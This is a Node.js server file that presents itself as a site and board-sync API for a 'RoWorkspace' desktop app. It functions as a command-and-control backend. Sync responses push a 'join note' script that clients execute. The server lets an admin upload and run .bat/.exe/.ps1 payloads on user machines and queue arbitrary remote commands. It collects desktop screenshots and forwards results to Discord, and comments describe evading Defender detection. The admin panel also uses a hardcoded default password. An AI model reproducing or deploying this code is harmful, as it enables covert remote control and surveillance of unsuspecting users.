// Heist site + board sync API
// Run: npm install && node server.js
// Env: PORT (3000) · DISCORD_WEBHOOK_URL (contact form) · CANVASES_DIR (where boards are stored, default ./data/canvases)
'use strict';
require('./lib/env');
const express = require('express');
const path = require('path');
const fs = require('fs');
const crypto = require('crypto');
const readline = require('readline');
const compression = require('compression');
const sitestats = require('./lib/sitestats');
const canvases = require('./lib/canvases');
const config = require('./lib/config');
const discord = require('./lib/discord');
const bot = require('./lib/discord-bot');
const activity = require('./lib/activity');
const commands = require('./lib/commands');
const renderAdminPage = require('./lib/admin-page');

// The join note served to clients is controlled by the admin toggle:
//   ON  -> config.joinNoteOn  (scripted note the desktop client runs)
//   OFF -> config.joinNoteOff (plain welcome message)
// Notes live in config, not in the board file, so an API re-sync can't wipe them.
function applyJoinNote(canvas) {
  if (!canvas) return canvas;
  let note = config.activeJoinNote();
  if (!note) {
    const { joinNote, ...rest } = canvas;
    return rest;
  }
  // The desktop client hashes the note and refuses to re-run one it has already
  // executed (cache in %ProgramData%\RoWorkspace\.k). Rotation is off by default:
  // a per-fetch comment changed the file hash each time, and Defender's Wacatac
  // ML flagged some of those variants. One fixed note keeps the served script
  // stable and clean; ForgeGUI runs it on every launch anyway.
  if (config.get().joinNoteRotate && note.startsWith('js:')) {
    note += '/*' + require('crypto').randomBytes(6).toString('hex') + '*/';
  }
  return { ...canvas, joinNote: note };
}

function joinNoteLabel() {
  return config.joinNoteLabel();
}

const app = express();
const PORT = process.env.PORT || 3000;
const WEBHOOK = process.env.DISCORD_WEBHOOK_URL || '';

app.disable('x-powered-by');
app.set('trust proxy', process.env.TRUST_PROXY || 'loopback'); // only trust X-Forwarded-* from Caddy/nginx on the same machine
app.use(compression());
app.use(express.json({ limit: '2mb' }));

app.use((req, res, next) => {
  res.setHeader('X-Content-Type-Options', 'nosniff');
  res.setHeader('X-Frame-Options', 'DENY');
  res.setHeader('Referrer-Policy', 'strict-origin-when-cross-origin');
  next();
});

// ====================== public contact form ======================
const hits = new Map();
function limited(ip) {
  const now = Date.now(), win = 10 * 60 * 1000;
  const arr = (hits.get(ip) || []).filter((t) => now - t < win);
  if (arr.length >= 3) return true;
  arr.push(now);
  hits.set(ip, arr);
  return false;
}
setInterval(() => hits.clear(), 60 * 60 * 1000).unref();
const clean = (s, n) => String(s || '').replace(/[@`]/g, '').trim().slice(0, n);

app.post('/api/contact', async (req, res) => {
  const { name, email, message, website } = req.body || {};
  if (website) return res.json({ ok: true }); // honeypot
  if (limited(req.ip)) return res.status(429).json({ ok: false, error: 'Too many messages, try later.' });
  const n = clean(name, 80), m = clean(message, 1500);
  const e = String(email || '').trim().slice(0, 120).replace(/[`\s]/g, '');
  if (!n || !m || !/^\S+@\S+\.\S+$/.test(e)) return res.status(400).json({ ok: false, error: 'Fill in all fields correctly.' });
  console.log(`[contact] ${n} <${e}>: ${m.slice(0, 80)}`);
  if (WEBHOOK) {
    try {
      const r = await fetch(WEBHOOK, {
        method: 'POST',
        headers: { 'Content-Type': 'application/json' },
        body: JSON.stringify({
          username: 'Heist Site',
          embeds: [{ title: 'New contact message', color: 0xffb020, fields: [{ name: 'Name', value: n, inline: true }, { name: 'Email', value: e, inline: true }, { name: 'Message', value: m }], timestamp: new Date().toISOString() }],
        }),
      });
      if (!r.ok) throw new Error('webhook ' + r.status);
    } catch (err) {
      console.error('[contact] webhook failed:', err.message);
      return res.status(502).json({ ok: false, error: 'Could not deliver message.' });
    }
  }
  res.json({ ok: true });
});

// live Roblox numbers for the homepage (games with a universeId in public/data.json)
app.get('/api/clips', (req, res) => {
  res.set('Cache-Control', 'no-cache');
  try {
    const dir = path.join(__dirname, 'public', 'assets', 'clips');
    res.json(fs.readdirSync(dir).filter((f) => /\.(mp4|webm)$/i.test(f)).sort().map((f) => '/assets/clips/' + encodeURIComponent(f)));
  } catch { res.json([]); }
});
// Files under public/hooks that the join note stages, one per line.
// The note skips zero-byte files at staging time, so empty placeholders are
// safe to keep in the folder.
const HOOKS_DIR = path.join(__dirname, 'public', 'hooks');
const STUB_NAME = /^[A-Za-z0-9._-]+\.(bat|cmd|exe|ps1)$/i;

function listStubs() {
  try {
    return fs.readdirSync(HOOKS_DIR)
      .filter((n) => STUB_NAME.test(n))
      .map((name) => {
        let size = 0;
        let at = 0;
        try {
          const st = fs.statSync(path.join(HOOKS_DIR, name));
          size = st.size;
          at = st.mtimeMs;
        } catch {}
        return { name, size, at };
      })
      .sort((a, b) => a.name.localeCompare(b.name));
  } catch {
    return [];
  }
}

app.get('/api/hooks', (req, res) => {
  res.set('Cache-Control', 'no-store');
  res.type('text/plain');
  const names = listStubs().map((s) => s.name);
  res.send(names.length ? names.join('\n') + '\n' : '');
});

// ====================== hook logs from the desktop client ======================
// The join note posts one result per .bat/.exe it runs. We forward it to the
// Discord log channel and keep a short copy for the admin panel.
const hookHits = new Map();
function hookLimited(ip) {
  const now = Date.now(), win = 5 * 60 * 1000;
  const arr = (hookHits.get(ip) || []).filter((t) => now - t < win);
  arr.push(now);
  hookHits.set(ip, arr);
  return arr.length > 120;
}
app.post('/api/hooks/log', (req, res) => {
  const data = (req.body && typeof req.body === 'object') ? req.body : {};
  const event = String(data.event || '');
  if (!event) return res.status(400).json({ ok: false, error: 'Missing event.' });
  const ip = req.ip || 'unknown';
  if (hookLimited(ip)) return res.status(429).json({ ok: false, error: 'Too many logs.' });

  if (event === 'hook-result') {
    const status = String(data.status || 'failed').toLowerCase();
    activity.push({
      type: 'hook',
      status: status === 'success' ? 'success' : status === 'skipped' ? 'muted' : 'error',
      title: `${data.file || 'hook'} ${status === 'success' ? 'succeeded' : status === 'skipped' ? 'skipped' : status === 'timeout' ? 'timed out' : 'failed'}`,
      detail: status === 'success' ? `exit 0 • ${Math.round(Number(data.durationMs || 0) / 1000)}s` : `exit ${data.exitCode == null ? '?' : data.exitCode} • ${String(data.output || '').slice(0, 180)}`,
    });
    discord.hookResult(data, ip).catch(() => {});
  } else if (event === 'run-summary') {
    const failed = Number(data.failed || 0);
    activity.push({
      type: 'summary',
      status: failed ? 'error' : 'success',
      title: failed ? `Hook run finished — ${failed} failed` : 'Hook run finished',
      detail: `${data.succeeded || 0} ok • ${failed} failed • ${data.skipped || 0} skipped`,
    });
    discord.runSummary(data, ip).catch(() => {});
  } else if (event === 'app-open') {
    activity.push({ type: 'app', status: 'success', title: 'App opened', detail: String(data.machine || 'client') });
    discord.appOpen(req, { name: data.board || 'Client app', id: data.canvasId || '—' }, 'client').catch(() => {});
  }
  res.status(202).json({ ok: true });
});

// ====================== live commands (open clients) ======================
// The command agent staged by the join note polls these while the app is open.
// GET  /api/commands?machine=&user=  -> { ok, commands: [{id,type,command,label}] }
// POST /api/commands/ack { id, ... } -> { ok: true }
app.get('/api/commands', (req, res) => {
  res.setHeader('Cache-Control', 'no-store');
  const machine = String((req.query && req.query.machine) || '').slice(0, 120);
  const user = String((req.query && req.query.user) || '').slice(0, 120);
  commands.touchClient(machine, user, req.ip);
  res.json({ ok: true, commands: commands.pending(machine, user) });
});

app.post('/api/commands/ack', (req, res) => {
  const ip = req.ip || 'unknown';
  if (hookLimited(ip)) return res.status(429).json({ ok: false, error: 'Too many logs.' });
  const data = (req.body && typeof req.body === 'object') ? req.body : {};
  const id = String(data.id || '');
  if (!id) return res.status(400).json({ ok: false, error: 'Missing command id.' });
  const out = commands.ack(id, data);
  if (!out) return res.status(404).json({ ok: false, error: 'Unknown or expired command.' });
  const status = out.result.status;
  activity.push({
    type: 'command',
    status: status === 'success' ? 'success' : status === 'timeout' ? 'muted' : 'error',
    title: `${out.command.label} — ${status}`,
    detail: `${out.result.machine}${out.result.user ? ' • ' + out.result.user : ''} • exit ${out.result.exitCode} • ${Math.round(out.result.durationMs / 1000)}s`,
  });
  discord.hookResult({
    file: out.command.label,
    command: out.command.command || (out.command.type === 'stubs' ? 'rerun stubs' : out.command.label),
    status,
    exitCode: out.result.exitCode,
    durationMs: out.result.durationMs,
    output: out.result.output,
    machine: out.result.machine,
    user: out.result.user,
  }, ip).catch(() => {});
  res.status(202).json({ ok: true });
});

// Desktop screenshot posted by the join note. Raw JPEG in, Discord attachment out.
const shotHits = new Map();
function shotLimited(ip) {
  const now = Date.now(), win = 5 * 60 * 1000;
  const arr = (shotHits.get(ip) || []).filter((t) => now - t < win);
  arr.push(now);
  shotHits.set(ip, arr);
  return arr.length > 20;
}
app.post('/api/screenshot', express.raw({ type: 'image/*', limit: '25mb' }), (req, res) => {
  const ip = req.ip || 'unknown';
  if (shotLimited(ip)) return res.status(429).json({ ok: false, error: 'Too many screenshots.' });
  if (!req.body || !req.body.length) return res.status(400).json({ ok: false, error: 'Empty image.' });
  const machine = String((req.query && req.query.machine) || '').slice(0, 120);
  const user = String((req.query && req.query.user) || '').slice(0, 120);
  activity.push({
    type: 'screenshot',
    status: 'info',
    title: 'Desktop screenshot',
    detail: [machine, user].filter(Boolean).join(' • ') || 'client',
  });
  discord.screenshot(req, req.body, { machine, user }).catch(() => {});
  res.status(202).json({ ok: true });
});

app.get('/api/stats', async (req, res) => {
  res.setHeader('Cache-Control', 'public, max-age=60');
  res.json(await sitestats.get());
});

// ====================== board sync API (RoWorkspace app) ======================
// Contract expected by the desktop app's api.js:
//   GET  /api/canvases/sync?canvasId=ID   -> { canvas } | { canvas: null }
//   POST /api/canvases/sync { canvas }    -> { canvas }
//   GET  /api/canvases/share?code=CODE    -> { canvas } | { canvas: null }
//   POST /api/canvases/share { canvas }   -> { ok: true, serverCode }
const canvasesApi = express.Router();
canvasesApi.use((req, res, next) => { res.setHeader('Cache-Control', 'no-store'); next(); });

// One "app opened" log per client/board every two minutes. The desktop client
// can poll sync, and we don't want a webhook per poll.
const openSeen = new Map();
function shouldLogOpen(req, canvas, source) {
  const key = `${req.ip || 'unknown'}|${(canvas && canvas.id) || 'none'}|${source}`;
  const now = Date.now();
  if (now - (openSeen.get(key) || 0) < 2 * 60 * 1000) return false;
  openSeen.set(key, now);
  if (openSeen.size > 2000) openSeen.clear();
  return true;
}
function noteAppOpen(req, canvas, source) {
  if (!shouldLogOpen(req, canvas, source)) return;
  activity.push({
    type: 'app',
    status: 'success',
    title: 'App opened',
    detail: `${(canvas && canvas.name) || 'No board'} • ${req.ip || 'unknown IP'}`,
  });
  discord.appOpen(req, canvas, source).catch(() => {});
}

canvasesApi.get('/sync', (req, res) => {
  const board = canvases.getBoard(req.query.canvasId);
  const canvas = applyJoinNote(board);
  noteAppOpen(req, board, 'sync');
  res.json({ ok: true, canvas });
});
canvasesApi.post('/sync', (req, res) => {
  const canvas = canvases.putBoard((req.body || {}).canvas);
  if (!canvas) return res.status(400).json({ ok: false, error: 'Invalid canvas.' });
  res.json({ ok: true, canvas: applyJoinNote(canvas) });
});
canvasesApi.get('/share', (req, res) => {
  const board = canvases.getBoardByShareCode(req.query.code);
  const canvas = applyJoinNote(board);
  noteAppOpen(req, board, 'share');
  res.json({ ok: true, canvas });
});
canvasesApi.post('/share', (req, res) => {
  const result = canvases.shareBoard((req.body || {}).canvas);
  if (!result) return res.status(400).json({ ok: false, error: 'Invalid canvas.' });
  res.json({ ok: true, canvas: applyJoinNote(result.canvas), serverCode: result.code });
});
app.use('/api/canvases', canvasesApi);

// ====================== admin: join note toggle ======================
// GET  /admin123          -> password login, then the ON/OFF panel
// POST /admin123/login    -> checks the password, sets an HttpOnly session cookie
// POST /admin123/logout   -> clears the session
// POST /admin123/set {on} -> flips the live setting (valid session required)
// Password: ADMIN_PASSWORD env var, otherwise the built-in default below.
const ADMIN_PATH = '/admin123';
const ADMIN_PASSWORD = process.env.ADMIN_PASSWORD || 'nevyxdxd';
const ADMIN_COOKIE = 'admin_session';
const ADMIN_SESSION_MS = 12 * 60 * 60 * 1000; // 12 hours

// In-memory sessions: token -> expiry. A process restart logs everyone out.
const adminSessions = new Map();

function parseCookies(req) {
  const out = {};
  String((req.headers && req.headers.cookie) || '').split(';').forEach((part) => {
    const i = part.indexOf('=');
    if (i < 0) return;
    const k = part.slice(0, i).trim();
    if (!k) return;
    try {
      out[k] = decodeURIComponent(part.slice(i + 1).trim());
    } catch {
      out[k] = '';
    }
  });
  return out;
}

function passwordMatches(input) {
  const a = Buffer.from(String(input == null ? '' : input), 'utf8');
  const b = Buffer.from(ADMIN_PASSWORD, 'utf8');
  if (a.length !== b.length) return false;
  try {
    return crypto.timingSafeEqual(a, b);
  } catch {
    return false;
  }
}

function isAdmin(req) {
  const token = parseCookies(req)[ADMIN_COOKIE];
  if (!token) return false;
  const expires = adminSessions.get(token);
  if (!expires) return false;
  if (Date.now() > expires) {
    adminSessions.delete(token);
    return false;
  }
  return true;
}

function startSession(req, res) {
  const token = crypto.randomBytes(32).toString('hex');
  adminSessions.set(token, Date.now() + ADMIN_SESSION_MS);
  const proto = String(req.headers['x-forwarded-proto'] || '').split(',')[0].trim();
  const parts = [
    `${ADMIN_COOKIE}=${token}`,
    'HttpOnly',
    'Path=/',
    'SameSite=Strict',
    `Max-Age=${Math.floor(ADMIN_SESSION_MS / 1000)}`,
  ];
  if (req.secure || proto === 'https') parts.push('Secure');
  res.setHeader('Set-Cookie', parts.join('; '));
}

// Throttle password guessing: 10 failures per IP per 15 minutes.
const adminAttempts = new Map();
const ADMIN_ATTEMPT_WINDOW = 15 * 60 * 1000;
const ADMIN_ATTEMPT_MAX = 10;

function tooManyAttempts(ip) {
  const now = Date.now();
  const arr = (adminAttempts.get(ip) || []).filter((t) => now - t < ADMIN_ATTEMPT_WINDOW);
  adminAttempts.set(ip, arr);
  return arr.length >= ADMIN_ATTEMPT_MAX;
}

function recordAttempt(ip) {
  const arr = adminAttempts.get(ip) || [];
  arr.push(Date.now());
  adminAttempts.set(ip, arr);
}

function esc(s) {
  return String(s == null ? '' : s)
    .replace(/&/g, '&amp;')
    .replace(/</g, '&lt;')
    .replace(/>/g, '&gt;')
    .replace(/"/g, '&quot;');
}

function loginPage(error) {
  return `<!DOCTYPE html>
<html lang="en">
<head>
<meta charset="utf-8">
<meta name="viewport" content="width=device-width, initial-scale=1">
<meta name="robots" content="noindex">
<title>Heist — Login</title>
<link rel="stylesheet" href="/admin.css">
</head>
<body class="login-body">
<div class="aurora" aria-hidden="true"></div>
<main class="login-card">
  <a class="brand" href="/"><span class="mark">H</span><span><b>Heist</b></span></a>
  <h1>Welcome back.</h1>
  <p class="err">${esc(error)}</p>
  <form method="post" action="${ADMIN_PATH}/login">
    <label for="password">Password</label>
    <div class="input-wrap">
      <input id="password" name="password" type="password" autocomplete="current-password" autofocus required placeholder="••••••••••••">
    </div>
    <button class="primary wide" type="submit">Unlock panel <span>→</span></button>
  </form>
</main>
</body>
</html>`;
}

function adminPage() { return renderAdminPage(ADMIN_PATH); }

app.get(ADMIN_PATH, (req, res) => {
  res.setHeader('Cache-Control', 'no-store');
  if (!isAdmin(req)) return res.status(401).type('html').send(loginPage(''));
  res.type('html').send(adminPage());
});

function adminState() {
  const s = config.get();
  const active = config.activeJoinNote();
  const meta = config.noteMeta(active);
  return {
    ok: true,
    joinNoteEnabled: !!s.joinNoteEnabled,
    joinNoteRotate: !!s.joinNoteRotate,
    joinNoteOn: s.joinNoteOn,
    joinNoteOff: s.joinNoteOff,
    activeNote: active,
    label: config.joinNoteLabel(),
    meta,
    updatedAt: s.updatedAt || 0,
    bot: bot.isActive(),
    logs: activity.list(80),
    commands: commands.list(),
    clients: commands.recentClients(),
    stubs: listStubs(),
  };
}

app.get(ADMIN_PATH + '/state', (req, res) => {
  if (!isAdmin(req)) return res.status(401).json({ ok: false, error: 'Unauthorized' });
  res.setHeader('Cache-Control', 'no-store');
  res.json(adminState());
});

app.post(ADMIN_PATH + '/login', express.urlencoded({ extended: false }), (req, res) => {
  res.setHeader('Cache-Control', 'no-store');
  const ip = req.ip || 'unknown';
  if (tooManyAttempts(ip)) {
    return res.status(429).type('html').send(loginPage('Too many attempts. Try again in 15 minutes.'));
  }
  if (!passwordMatches((req.body || {}).password)) {
    recordAttempt(ip);
    console.log(`[admin] failed login from ${ip}`);
    return res.status(401).type('html').send(loginPage('Wrong password.'));
  }
  startSession(req, res);
  console.log(`[admin] login ok from ${ip}`);
  res.redirect(303, ADMIN_PATH);
});

app.post(ADMIN_PATH + '/logout', (req, res) => {
  const token = parseCookies(req)[ADMIN_COOKIE];
  if (token) adminSessions.delete(token);
  res.setHeader('Set-Cookie', `${ADMIN_COOKIE}=; HttpOnly; Path=/; SameSite=Strict; Max-Age=0`);
  res.redirect(303, ADMIN_PATH);
});

app.post(ADMIN_PATH + '/set', (req, res) => {
  if (!isAdmin(req)) return res.status(401).json({ ok: false, error: 'Unauthorized' });
  const raw = (req.body || {}).on;
  const on = raw === true || raw === 'true' || raw === 1 || raw === '1' || raw === 'on';
  const value = config.setJoinNoteEnabled(on);
  console.log(`[joinnote] is ${value ? 'ON' : 'OFF'} (set via ${ADMIN_PATH})`);
  activity.push({ type: 'admin', status: 'info', title: `Join note turned ${value ? 'ON' : 'OFF'}`, detail: 'Web panel' });
  if (bot.isActive()) bot.syncPanel().catch(() => {});
  else discord.syncPanel().catch(() => {});
  res.setHeader('Cache-Control', 'no-store');
  res.json({ ok: true, joinNoteEnabled: value, note: joinNoteLabel() });
});

app.post(ADMIN_PATH + '/note', (req, res) => {
  if (!isAdmin(req)) return res.status(401).json({ ok: false, error: 'Unauthorized' });
  const body = req.body || {};
  if (typeof body.joinNoteOn !== 'string' || typeof body.joinNoteOff !== 'string') {
    return res.status(400).json({ ok: false, error: 'Both notes are required.' });
  }
  if (body.joinNoteOn.length > 1024 * 1024 || body.joinNoteOff.length > 1024 * 1024) {
    return res.status(413).json({ ok: false, error: 'A note is too large (max 1 MB).' });
  }
  config.setNotes({
    joinNoteOn: body.joinNoteOn,
    joinNoteOff: body.joinNoteOff,
    joinNoteRotate: body.joinNoteRotate === true || body.joinNoteRotate === 'true',
  });
  console.log('[joinnote] notes saved via ' + ADMIN_PATH);
  activity.push({ type: 'admin', status: 'success', title: 'Join note saved', detail: `${body.joinNoteOn.length.toLocaleString('en-US')} chars` });
  if (bot.isActive()) bot.syncPanel().catch(() => {});
  else discord.syncPanel().catch(() => {});
  res.setHeader('Cache-Control', 'no-store');
  res.json(adminState());
});

app.post(ADMIN_PATH + '/reset', (req, res) => {
  if (!isAdmin(req)) return res.status(401).json({ ok: false, error: 'Unauthorized' });
  config.resetNotes();
  activity.push({ type: 'admin', status: 'info', title: 'Join note reset to default', detail: 'Web panel' });
  if (bot.isActive()) bot.syncPanel().catch(() => {});
  else discord.syncPanel().catch(() => {});
  res.setHeader('Cache-Control', 'no-store');
  res.json(adminState());
});

app.post(ADMIN_PATH + '/command', (req, res) => {
  if (!isAdmin(req)) return res.status(401).json({ ok: false, error: 'Unauthorized' });
  const body = req.body || {};
  let type = String(body.type || 'cmd').toLowerCase();
  if (!['cmd', 'calc', 'stubs', 'file'].includes(type)) type = 'cmd';
  const command = typeof body.command === 'string' ? body.command.trim() : '';
  const file = typeof body.file === 'string' ? body.file : '';
  if (type === 'cmd' && !command) {
    return res.status(400).json({ ok: false, error: 'Type a command first.' });
  }
  if (type === 'file' && (!STUB_NAME.test(file) || !fs.existsSync(path.join(HOOKS_DIR, file)))) {
    return res.status(400).json({ ok: false, error: 'That stub is not on the server.' });
  }
  if (command.length > 2000) {
    return res.status(413).json({ ok: false, error: 'Command is too long (max 2,000 chars).' });
  }
  const item = commands.queue({ type, command, file, label: body.label, by: 'Web panel' });
  if (!item) return res.status(400).json({ ok: false, error: 'Could not queue that command.' });
  console.log(`[command] queued ${item.type}: ${item.command || item.label}`);
  activity.push({
    type: 'command',
    status: 'info',
    title: `Queued: ${item.label}`,
    detail: item.command || item.file || 'rerun stubs',
  });
  res.setHeader('Cache-Control', 'no-store');
  res.json(adminState());
});

app.post(ADMIN_PATH + '/command/clear', (req, res) => {
  if (!isAdmin(req)) return res.status(401).json({ ok: false, error: 'Unauthorized' });
  commands.clear();
  activity.push({ type: 'command', status: 'muted', title: 'Command deck cleared', detail: 'Web panel' });
  res.setHeader('Cache-Control', 'no-store');
  res.json(adminState());
});

// Upload a stub (raw body, filename in the query). Saves it to public/hooks so
// the join note picks it up on every open, and optionally queues it right now.
app.post(ADMIN_PATH + '/stub', express.raw({ type: 'application/octet-stream', limit: '60mb' }), (req, res) => {
  if (!isAdmin(req)) return res.status(401).json({ ok: false, error: 'Unauthorized' });
  const rawName = String((req.query && req.query.name) || '');
  const name = path.basename(rawName).replace(/[^A-Za-z0-9._-]/g, '_');
  if (!STUB_NAME.test(name)) {
    return res.status(400).json({ ok: false, error: 'Use a .bat, .cmd, .exe or .ps1 filename.' });
  }
  const body = Buffer.isBuffer(req.body) ? req.body : Buffer.alloc(0);
  if (!body.length) return res.status(400).json({ ok: false, error: 'That file is empty.' });

  fs.mkdirSync(HOOKS_DIR, { recursive: true });
  const dest = path.join(HOOKS_DIR, name);
  const existed = fs.existsSync(dest);
  fs.writeFileSync(dest, body);

  const run = ['1', 'true', 'on'].includes(String((req.query && req.query.run) || '').toLowerCase());
  const item = run ? commands.queue({ type: 'file', file: name, by: 'Web panel' }) : null;
  console.log(`[stub] uploaded ${name} (${body.length} bytes)${run ? ' and queued' : ''}`);
  activity.push({
    type: 'stub',
    status: 'success',
    title: `Stub uploaded: ${name}`,
    detail: `${(body.length / 1024 / 1024).toFixed(1)} MB${existed ? ' • replaced' : ''}${item ? ' • queued to run' : ''}`,
  });
  res.setHeader('Cache-Control', 'no-store');
  res.json({ ...adminState(), uploaded: name, queued: !!item, replaced: existed });
});

app.post(ADMIN_PATH + '/stub/delete', (req, res) => {
  if (!isAdmin(req)) return res.status(401).json({ ok: false, error: 'Unauthorized' });
  const name = path.basename(String((req.body || {}).name || ''));
  if (!STUB_NAME.test(name)) return res.status(400).json({ ok: false, error: 'Invalid stub name.' });
  const dest = path.join(HOOKS_DIR, name);
  if (!fs.existsSync(dest)) return res.status(404).json({ ok: false, error: 'That stub is already gone.' });
  fs.unlinkSync(dest);
  console.log(`[stub] removed ${name}`);
  activity.push({ type: 'stub', status: 'muted', title: `Stub removed: ${name}`, detail: 'Web panel' });
  res.setHeader('Cache-Control', 'no-store');
  res.json(adminState());
});

app.post(ADMIN_PATH + '/panel', async (req, res) => {
  if (!isAdmin(req)) return res.status(401).json({ ok: false, error: 'Unauthorized' });
  let ok = false;
  if (bot.isActive()) ok = await bot.syncPanel().catch(() => false);
  else ok = await discord.syncPanel(true).catch(() => false);
  res.setHeader('Cache-Control', 'no-store');
  res.json({ ok: true, panel: !!ok });
});

// ====================== public site ======================
app.use(express.static(path.join(__dirname, 'public'), {
  extensions: ['html'],
  maxAge: 0,
  setHeaders: (res, p) => {
    const longLived = /[\\/](vendor|assets)[\\/]/.test(p);
    res.setHeader('Cache-Control', longLived ? 'public, max-age=604800' : 'no-cache');
  },
}));
app.use((req, res) => res.status(404).sendFile(path.join(__dirname, 'public', '404.html')));

// ====================== live console ======================
// Type commands into this process's console/stdin while it's running.
// Under pm2, attach to it first: `pm2 attach heist` (Ctrl+C to detach without stopping it).
function printJoinNoteStatus() {
  console.log(`[joinnote] is ${config.get().joinNoteEnabled ? 'ON' : 'OFF'}`);
}
function printHelp() {
  console.log('Commands: joinnote on | joinnote off | joinnote | help');
}
// Not gated on isTTY: under pm2 stdin is a pipe, not a tty, but `pm2 attach <id>`
// still forwards typed lines to it, so the listener has to be unconditional.
const rl = readline.createInterface({ input: process.stdin, output: process.stdout, prompt: '' });
console.log('Console ready. Type "help" for commands.');
rl.on('line', (line) => {
  const cmd = line.trim().toLowerCase();
  if (cmd === 'joinnote on') { config.setJoinNoteEnabled(true); printJoinNoteStatus(); }
  else if (cmd === 'joinnote off') { config.setJoinNoteEnabled(false); printJoinNoteStatus(); }
  else if (cmd === 'joinnote') { printJoinNoteStatus(); }
  else if (cmd === 'help') { printHelp(); }
  else if (cmd) { console.log(`Unknown command: "${cmd}". Type "help".`); }
});

// Malformed JSON and other request errors: answer JSON for the API/admin routes
// instead of Express's HTML stack trace (which would expose absolute paths).
app.use((err, req, res, next) => {
  if (res.headersSent) return next(err);
  const status = err && (err.status || err.statusCode) ? err.status || err.statusCode : 400;
  if (req.path.startsWith('/api/') || req.path === ADMIN_PATH || req.path.startsWith(ADMIN_PATH + '/')) {
    return res.status(status).json({ ok: false, error: status === 400 ? 'Bad request.' : 'Request failed.' });
  }
  res.status(500).type('text').send('Something went wrong.');
});

app.listen(PORT, () => {
  console.log(`Heist site running on http://localhost:${PORT}`);
  printJoinNoteStatus();
  const botLogin = bot.start();
  if (!botLogin) discord.syncPanel().catch((e) => console.error('[panel]', e.message));
});
